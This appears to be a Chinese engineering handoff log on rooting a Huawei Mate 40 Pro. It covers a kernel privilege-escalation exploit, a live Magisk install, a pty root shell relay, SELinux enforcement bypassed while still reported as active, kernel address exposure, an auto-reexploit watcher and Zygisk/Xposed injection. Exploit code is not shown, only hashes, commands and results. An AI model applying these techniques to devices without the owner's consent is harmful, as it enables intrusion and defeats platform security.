## 27. pty 对齐（item 2）— 通过（vi/top/Ctrl+C 全可用）

### 27.1 实现（对齐上游 17a11e9 relay 拆分 + d59c4f4 /dev/.hagisk_dev IPC）
我们的 relay.c 本身已含完整 pty 实现（/dev/ptmx + TIOCSCTTY + hu_sock_handle_tty），
本次在 fops.c 的 ROOT_SHELL_ONLY 提前退出路径新增 **PTY_RELAY=1** 模式：
- worker fork root_cmd_runner（保留文件通道）后，自己部署 hu 到 /dev/.hagisk_dev/hu
  并直接跑 relay serve 循环（hu_sock_init/hu_sock_pump/tty_pump）
- 关键修复：hvc3 permissive 由 supervisor 在 worker fork 之后才安装，所以首次
  mkdir /dev/.hagisk_dev 与 abstract-socket bind 会被 SELinux 拒绝 →
  改为**部署 400 次重试（40s）+ serve 循环内持续重试部署与 socket bind**
- 实测部署日志：`fk3: pty_relay socket bound late` + `fk3: pty_relay hu deploy retried ok`
- autoroot.ps1 已加 `PTY_RELAY=1` → **每次开机自动同时提供文件 root 通道 + 交互 pty root shell**

### 27.2 验收（`NOH-Probe/logs/PTY_TEST.txt`）
```
$ id        uid=0(root) gid=0(root) groups=0(root),1000(system),2000(shell)
            context=u:object_r:property_info:s0     ← init 域 relay
$ tty       /dev/pts/1
$ stty size 24 80
$ top -n 1  完整渲染（Tasks/Mem/Swap/CPU/进程表，隔行空行是 pty 换行特性）
$ sleep 120 然后 Ctrl-C → ^C，提示符返回（130），AFTER_CTRLC 正常打印
$ /data/adb/magisk/busybox vi 全屏编辑 → 输入 hello-from-pty → :wq →
  状态栏 "'...' 1L, 15C" → cat 回读 hello-from-pty ✓
```
注：HarmonyOS 无 /system/bin/vi，用 Magisk 自带 busybox vi 完成全屏编辑器验收。

### 27.3 使用
```bash
# 交互式 pty root shell（-t -t 强制远端 pty 分配）
adb shell -t -t /dev/.hagisk_dev/hu -t
# 单条命令
adb shell /dev/.hagisk_dev/hu -c 'id'
```

---

## 28. Manager UI 验收（item 3，用户手动完成）— 闭环

### 28.1 状态页（用户确认 + 截图）
- 主页显示 **Magisk 31.1 (31100)**（已安装状态，带"重新安装"按钮）
- **Zygisk：禁用**（与我们的 zygisk=0 设置一致）
- **Ramdisk：是**
- App 版本 31.1(31100)，包名 com.topjohnwu.magisk
- 底部导航：模块 / 超级用户 / 主页 / 日志 / 设置
- 证据：`NOH-Probe/logs/cur_screen.png`、`su_tab*.png`

### 28.2 授权管理（用户手动验证通过）
- 用户在「超级用户」页勾选应用后，该应用即获得 root —— 这是 Magisk 的标准授权模型
- 设备策略库（`magisk --sqlite "SELECT ... FROM policies"`）当前：
  uid=1000/10317/10200 allow(2)；shell uid=2000 已恢复 allow
- 管理器包 uid 曾变化（10200→10448，重装所致），旧行不影响使用；magiskd 对 manager 应用自动识别放行

### 28.3 授权模型说明（回答"是不是软件特性"）
- 是，Magisk/KernelSU 同款设计：管理器维护"每应用 allow/deny 策略"
  - Magisk：策略在 /data/adb/magisk.db 的 policies 表（magiskd 用户态判定）
  - KernelSU：allowlist 在内核模块（ksu 内核态判定，ksud/管理器写）
- 两条授权路径并存：
  1. 首次 su 请求 → 管理器弹窗/通知 → 允许/拒绝
  2. 管理器「超级用户」列表手动勾选（预授权/改授权）—— 用户本次走的就是这条
- 之前 adb shell 的 su 被 "Permission denied" 是因为测试时删掉了 shell(2000) 的策略行、且请求路径走"询问"；用户手动勾选成功证明管理器与策略链路正常，同时闭环了授权管理验收。
- KernelSU 在本机不可用（无 CONFIG_KPROBES，LKM 不匹配，见 §5D/旧档），Magisk 为当前唯一可用管理器；两者授权体验等价，差异在实现层（详见 §20.5 Zygisk 等）。

### 28.4 验收清单最终状态
| 项 | 状态 |
|---|---|
| Magisk 31.1 live 安装 + magiskd | ✅ |
| su 通道（Magisk 原生，uid 2000→root） | ✅（策略已恢复，`/debug_ramdisk/su -c id -u`=0） |
| 模块系统 + systemless overlay 传播 | ✅（§25：system_server/常驻 app 命名空间均可见） |
| 状态页识别 magiskd | ✅（31.1/Zygisk 禁用/Ramdisk 是） |
| 授权管理（勾选应用→获得 root） | ✅（用户手动） |
| 长稳（82min Doze + 5GB 压力） | ✅（§24） |
| pty 交互 shell（vi/top/Ctrl-C） | ✅（§27） |
| 写保护守卫 | ✅（§26） |
| Zygisk | ⛔ 按计划关闭（签名存档 §20.5） |

---

## 29. 最终交付状态（2026-12-02 20:25 归档）

### 29.1 项目一句话
NOH-AN00（Mate 40 Pro 5G，HarmonyOS 4.0.0.136，内核 5.10.43 #1 SMP PREEMPT 2024-04-26）
通过 CVE-2026-43499 GhostLock 原语取得**临时 root**，完成 Magisk 31.1 live 安装（magiskd + su +
管理器 + 模块系统），并交付 autoroot 自动重装闭环、交互 pty root shell、写保护守卫。

### 29.2 最终版本指纹
```
cve.so (exploit)   sha256 2c6a04cf7030cca586b9f97284780a1e7f8b3456f8d240c3f0ce94ecfddc1573  4,649,032 B
hu (root 客户端)   sha256 c0ddeddf585b00c3fd2e9afa6aae70032fcbcb5b05e2d4a7b35136723ad96e58  2,227,016 B
trace_dump         sha256 dccecf10f066debcab3d5414ddab277f4fe22a4cf21a35244e6a1764a65aef6f
su (NOH 通道脚本)  sha256 ee10f3ba7a4011c783bbb741005ad25c7cc08b7f825a176b6a8b114802cd1433
autoroot.ps1       sha256 ffeeff468b6d4823cbf2d241b85a60b01514414f102d25850fd6a60d2adf8341
设备存档：NOH-Probe/backup/FINAL_20261202_2022/（8.8 MB，含 bin/scripts/tools/evidence/refs + SHA256SUMS.txt）
```

### 29.3 能力矩阵（全部实测）
| 能力 | 状态 | 证据/说明 |
|---|---|---|
| 临时 root（uid=0） | ✅ | su/pty/hu 三种通道均返回 uid=0 |
| Magisk 31.1 live 安装（RAM-only） | ✅ | magiskd 稳定运行；重启后 autoroot 自动重装 |
| 原生 su（MagiskSU） | ✅ | `/debug_ramdisk/su -c id -u`=0（策略表 allow） |
| Magisk 管理器 | ✅ | 主页识别 31.1/Zygisk 禁用/Ramdisk 是；超级用户页勾选授权生效 |
| 模块系统（systemless overlay） | ✅ | 模块 post-fs-data 执行、/system/etc overlay 挂载、system_server/常驻 app 命名空间可见 |
| SELinux permissive（行为层） | ✅ | mount/写系统文件/chmod 全通过；getenforce 仍显示 Enforcing（设计如此） |
| kallsyms 真实地址 | ✅ | 固定 kptr_restrict=0；ground truth 240,795 符号 |
| /proc/iomem 真实物理地址 | ✅ | 读得 00000000-0fffffff System RAM 等真实布局 |
| extras：resetprop / bind-mount / 冻结应用 / dd 分区 | ✅ | 见 §21.3、EXTRAS_FOCUSED |
| 交互 pty root shell（vi/top/Ctrl-C） | ✅ | §27；`adb shell -t -t /dev/.hagisk_dev/hu -t` |
| autoroot 自动重装闭环 | ✅ | §23/29.4；每 boot 自动 root+Magisk |
| 长稳（82min Doze + 5GB 内存压力） | ✅ | §24 |
| 写保护守卫（防砖） | ✅ | §26 |
| Zygisk | ⛔ 关闭 | §20.5（签名存档，NOH 上 libzygisk 崩 zygote；Magisk 31.1 已无内置 Zygisk） |

### 29.4 autoroot 统计（截至归档）
```
boots=17 resolved=10 ok=9 fail=1  success_rate=90%
root_time_s : min=150 median=155 max=544   （开机→root）
total_time_s: min=161 median=168 max=560   （开机→Magisk su 可用）
```
- 唯一 FAIL（17:03:54）是 watcher 启动时机与设备重启重叠（slide base 未取到），非 exploit 失败
- 最慢一轮 544s：exploit attempt1 未中、重试命中
- 统计工具：`tools/autoroot_stats.py`（读 NOH-Probe/logs/autoroot.txt）

### 29.5 快速使用（重启后即可用）
```
1) 开机后 autoroot 自动执行（约 2~3 分钟）：提权 → Magisk live 装 → su 就绪
   （watcher: autoroot.ps1 -AutoRebootOnFail；日志 NOH-Probe/logs/autoroot.txt）
2) 原生 su：    adb shell /debug_ramdisk/su -c 'id'
3) 交互 pty：   adb shell -t -t /dev/.hagisk_dev/hu -t     # vi/top/Ctrl-C 可用
4) 单条 root：  adb shell /dev/.hagisk_dev/hu -c 'id'
5) 备用通道：   adb shell /data/local/tmp/su -c 'id'
6) 模块安装：   adb shell /debug_ramdisk/magisk --install-module xxx.zip
   （装完需让 watcher 下一轮重装或软重启触发挂载；见 §25）
7) 守卫：       . /data/local/tmp/guard.sh（guard_dd / guard_mount / guard_backup_system）
```

### 29.6 文件索引
| 路径 | 内容 |
|---|---|
| HANDOFF.md（本文件） | 全程记录 §0–§29 |
| NOH-Probe/backup/FINAL_20261202_2022/ | **最终交付包**（bin/scripts/tools/evidence/refs + SHA256SUMS） |
| IonStack-HW/ | 移植工程源码（WLZ target + NOH 适配 + §27 PTY_RELAY 补丁） |
| IonStack-HW/build/WLZ-AN00/bin/cve-2026-43499 | 最终 exploit 构建（= 包内 bin/cve.so） |
| tools/ | sym.py（ground truth 符号）、autoroot_stats.py、guard.sh、magisk_chain.sh、magisk_setup_patched.sh（EBG 版）、noh_ns_test.sh、check_hardening.py、harden_regress.py |
| autoroot.ps1 / autoroot_stats_test.ps1 / stability_test.ps1 / pty_accept.ps1 | 闭环 watcher / 统计 / 长稳 / pty 验收脚本 |
| NOH-Probe/logs/ | STABILITY_TEST、PTY_TEST、GUARD_TEST、EXTRAS_*、MAGISK_EVIDENCE、PERFECT_ROOT_*、ZYGISK_TOMBSTONE、autoroot.txt 等 |
| NOH-Probe/dumps/ | kallsyms_full.txt（240,795 符号，11MB）+ meta/analysis、iomem.txt |
| NOH-Probe/lio-port/ | LIO-AL00-Proot 参考包（Magisk live 安装蓝本 + payload + 管理器 APK） |
| NOH-Probe/ebg/ | IonStack-EBG 参考（zygisk 修正版设备脚本、extras 清单、踩坑记录） |
| NOH-Probe/ionstack-hw/ | 上游加固 commit 离线 diff（44a4247/c3c3394/3521574/d59c4f4/17a11e9） |
| NOH-Probe/m60p/、mate60/、docs/ | M60P BakaSU 包、Mate60 仓库源码、早期文档 |
| NOH-firmware/ | 固件符号表、target.conf、Image.elf/nm 等 |

### 29.7 已知限制（如实）
1. **临时性**：root/Magisk 均为 RAM 状态，硬重启即失效；autoroot watcher 负责自动重装（PC 侧需保持 adb 连接；纯手机侧无持久化入口，APK 方案受 Android 10+ W^X/SELinux 限制不可行）
2. **成功率**：90%（10 次可解析引导中 9 成功）；爆炸半径包括内核 page 捕获概率与偶发 BBOX 重置；失败由 watcher 自动重试
3. **Zygisk 不可用**：NOH 上 libzygisk 注入导致 zygote fork 检查失败（FD8 FIFO abort）→ 已强制 zygisk=0；真 Zygisk 需 zygisksu 模块（未做，可选）
4. **KernelSU 不可用**：NOH 内核无 CONFIG_KPROBES，LKM 不匹配；Magisk 为唯一管理器
5. **管理器 UI**：状态页/超级用户授权已验证；华为对 shell 隐藏第三方 activity 解析（am start 无法拉起），锁屏后需人工解锁操作
6. **模块挂载时机**：已运行时 `magisk --post-fs-data` 为 no-op；模块需随下一轮 watcher 重装（或软重启）生效
7. **SELinux 显示层**：getenforce 仍 Enforcing（行为层已 permissive）；深度检测面存在
8. **设备安全**：本机锁屏密码未触碰；测试模块已删除；守卫工具对裸块写/rw 挂载默认拦截
9. **iomem 部分条目**仍被华为内核屏蔽地址（§18）；kallsyms 已全量

### 29.8 归档动作（本轮）
- 删除测试模块 `/data/adb/modules/noh_overlay_test`、`testmod` 及 modules_update 残留
- 清理 /data/local/tmp 测试脚本/日志/旧全量备份（保留工具链与 curated 备份 722KB）
- 固化最终交付包 NOH-Probe/backup/FINAL_20261202_2022/ + SHA256SUMS.txt
- 设备当前状态：uptime 1612s、Magisk 31.1 运行中、magiskd 13093、hu pty relay 在线、kptr_restrict=0

### 29.9 归档完整性（2026-12-02 20:31 补全）
- **源码可重建性**：IonStack-HW 的 NOH 改动已提交（commit `0e39dcb`，15 files +1370/−188），
  并以 `source/IonStack-HW-NOH-port.patch` + `git_head.txt` + `diff_stat.txt` 入包
- **交付包扩展**：`NOH-Probe/backup/FINAL_20261202_2022/` = 307 files / 43.8 MB
  - `bin/` 产物与设备工具；`scripts/` 闭环脚本；`tools/` 分析工具；`evidence/` 实测日志
  - `refs/` 参考包（lio-port 完整含 Magisk-31.1.apk+payload、ebg、5 个 upstream commit diff、
    Image.nm.txt 固件符号、kallsyms_full.txt 240,795 符号、iomem、target.conf）
  - `source/` 源码 patch；`root_tooling/` 工作区研究脚本（.ps1/.c/.h/.sh 文本）
  - `README.txt` / `REFS.txt` / `SHA256SUMS.txt`（306 项哈希，全量校验通过）
- **单文件归档**：`NOH-Probe/backup/FINAL_20261202_2022.7z`（15.2 MB，LZMA2；含 307 files）
  + `FINAL_20261202_2022.7z.sha256`
- **未归档项（说明）**：NOH-firmware 的 Image.elf/raw（158 MB，可从固件重新提取）、
  Android NDK 工具链（标准环境）、设备内历史 cve*.so 旧构建与早期 exe 探针（可重编）。

### 29.10 掉线恢复脚本（2026-12-02 20:35 补）
- 新增 `noh-recover.ps1`（工作区根 + 归档 `scripts/`）：一键恢复入口
  - 先检测是否已有 autoroot watcher 在跑（避免同一 boot 双跑 exploit）；有则只打印状态
  - 否则：重启 adb server → 等设备 → 检查/补齐设备端工具（缺则从归档 bin/ 推送）→ 启动 watcher
  - 用法：`powershell -NoProfile -ExecutionPolicy Bypass -File <ws>\noh-recover.ps1`
- 归档已更新（307→308 files，含 SHA256SUMS 重生成与 7z 重打包）

### 29.11 使用教程（2026-12-02 20:40 补）
- 新增 `usage.md`（工作区根 + 归档根）：面向使用者的完整教程
  - 快速开始 3 步、日常 root 命令/pty 交互、Magisk 管理器/模块/授权、高级技巧
    （符号表/iomem/守卫/长稳/统计）、FAQ 10 问、安全边界、文件地图、命令速查、卸载清理
  - 归档更新：`FINAL_20261202_2022/` 现 309 files；7z 重新打包

---

## 30. LSPosed 等价方案落地：Zygisk Next + Vector（2026-12-02 21:20）

> 目标：在已有临时 root + Magisk 31.1 live 的 NOH-AN00 上落地 LSPosed 等价栈。
> 结论：**全链路成功** —— ZN 注入 zygote → Vector v2.2 加载 → 真实 Xposed 模块（com.omarea.vtools）hook 生效。
> 详细报告：`NOH-Probe/zygisk/README.md`；证据：`NOH-Probe/zygisk/stage_{a,b,d}/`

### 30.1 名词与路线
- **Vector**（JingMatrix）= LSPosed 继任的现代 Xposed 框架（LSPlant + Xposed API + libxposed API），本身是 **Zygisk 模块**
- **Zygisk Next 1.5.3**（zygisksu）= 提供注入层（zygiskd ptrace-seize init + TRACEFORK，捕获 zygote execve 注入 libzygisk.so）
- **NeoZygisk v2.4** 已下载备用（若 ZN 路线失败时的 C 阶段分支；本次未用）

### 30.2 阶段 A（地基，通过）
- A1：`PTRACE_SEIZE(pid 1, TRACEFORK|TRACEEXEC|TRACECLONE)` → **rc=0**（uid=0，无 Yama）；SEIZE running tracee 需 INTERRUPT 后才可 DETACH（ESRCH 正常），退出后无 TracerPid 残留
- A2：`stop/start` 重启 zygote → **24s 内 boot_completed 自动恢复**；zygote/system_server pids 换新；三通道与 magiskd 存活
- 源码/证据：`NOH-Probe/zygisk/stage_a/`

### 30.3 阶段 B（ZN 注入，一次通过）
EBG 两遍法（适配 live Magisk）：
1) `magisk --install-module zygisknext-1.5.3.zip` → 手动 cp `modules_update/zygisksu → modules/` → `rm disable`
2) 第一遍 `FORCE=1 setup.sh up`（起 magiskd）
3) sqlite 写 `zygisk=0`（必须 magiskd 起来后）
4) 第二遍 `FORCE=1 setup.sh up`（post-fs-data 起 zygiskd → 重启 zygote 注入）
5) 结果：ZN 自检 `[✅arkinit, ✅zygote, ✅zygote_secondary, Root: ✅Magisk (31100)]`；zygote maps 3 段 libzygisk.so；abort_msg 空；系统稳定
- **与 16:58 的 FIFO tombstone 不同**：本次完整配方条件下 NOH 未触发华为 FD 检查，阶段 C 分支不需要
- 日志：`NOH-Probe/zygisk/stage_b/stage_b_device.log`

### 30.4 阶段 D（Vector + 真实模块 hook，通过）
1) 安装 `vector-v2.2-release.zip` → `magisk --install-module` + cp 到 `/data/adb/modules/zygisk_vector`
2) `FORCE=1 setup.sh up` 重启 zygote → ZN 加载 `zygisk_vector/zygisk/arm64-v8a.so`
3) `sh service.sh` 起 daemon → **vectord 运行**（user system）
4) `pm install -r -g manager.apk` → **org.matrix.vector.manager**；通知 "Vector 已加载"
5) `cli modules enable com.omarea.vtools` + `cli scope set ... com.android.settings/0`
6) **logcat 实证 hook 生效**（Settings 进程 31000）：
   ```
   V Vector : Loading Vector/Xposed for com.android.settings (UID: 1000)
   V VectorLegacyBridge: Loading legacy module com.omarea.vtools from /data/app/.../base.apk
   V VectorLegacyBridge:   Loading class com.omarea.xposed.XposedInterface
   ```
7) Vector CLI：Framework 2.2 / API 102 / Enabled Modules 1

### 30.5 崩溃守卫 + autoroot 集成
- `tools/zygisk_guard.sh`：状态机（boot_id, streak, phase）；`check`（每 boot）对连续 2 次 "armed 未 stable" 自动 disable zygisksu + zygisk_vector 并置 zygisk=0；`arm` 在注入 setup 前；`stable` 在 boot 健康 120s 后
- `tools/magisk_chain.sh`：每 boot 开头 guard check/arm → setup（自动起 zygiskd）→ 自动启动 vectord → 延迟 stable
- `autoroot.ps1`：Ensure-Tools 每次 boot 强制刷新 chain/guard/stage 脚本与 su；重启 watcher 已生效（21:18:49 ROOT+MAGISK ready，chain 完整跑通）
- 当前设备全栈：magiskd + su(0) + ZN 注入 + Vector 2.2 + vtools enabled + vectord 9876 + 三通道 uid=0，boot_completed=1

### 30.6 待办
1. 一次真实 reboot 验证 autoroot 端到端自动恢复 ZN+Vector（观察 zygote maps / vectord / cli status）
2. 管理器 UI 需用户解锁后从系统通知进入（锁屏中；华为隐藏 shell 拉起第三方 Activity）
3. 可选：用一个依赖 hook 行为的场景验证（当前已证明模块被加载/初始化）
4. 保持 zygisk=0；bootloop 由 guard 兜底（≥2 次未稳定自动 disable 模块）

### 30.7 新增/修改文件
| 文件 | 说明 |
|---|---|
| `NOH-Probe/zygisk/README.md` | 本研究完整报告 |
| `NOH-Probe/zygisk/stage_a/*` | A1 源码/结果、A2 结果 |
| `NOH-Probe/zygisk/stage_b/*`、`stage_d/*` | B/D 设备日志、注入 logcat、管理器截图、全栈快照 |
| `NOH-Probe/zygisk/modules/*.zip` | ZN 1.5.3 / Vector 2.2 / NeoZygisk 2.4 |
| `tools/zygisk_guard.sh` | 崩溃守卫（新） |
| `tools/zygisk_stage_b.sh` | B 执行脚本（新） |
| `tools/zygisk_stage_d.sh` | D 执行脚本（新） |
| `tools/magisk_chain.sh` | 更新：guard check/arm + 自动起 vectord + 延迟 stable |
| `autoroot.ps1` | 更新：Ensure-Tools 强制刷新 chain/guard/stage/su |
| `tools/su` | 修复：`printf '%s' "$cmd"` 引号（防止命令空格丢失） |

### 30.8 端到端重启验证（2026-12-02 21:28，通过）
- `adb reboot` 后 autoroot 自动恢复：21:21:30 检测新 boot → 21:26:32 ROOT CONFIRMED → 21:27:29 Magisk ready
- **ZN 自动注入**：zygote maps 3 段 libzygisk.so，自检 `[✅arkinit, ✅zygote, ✅zygote_secondary, Root: ✅Magisk (31100)]`
- **Vector 自动加载**：zygote maps 3 段 `zygisk_vector/zygisk/arm64-v8a.so`；vectord pid 29261 由 chain 自动启动
- Vector CLI: Framework 2.2 / API 102 / Enabled Modules 1；com.omarea.vtools 配置持久化仍 enabled
- 三通道 uid=0；boot_completed=1
- 证据：`NOH-Probe/zygisk/post_reboot_restore.txt`
- 结论：**重启后全栈自动恢复，无需人工干预**（manager UI 除外，需解锁查看）
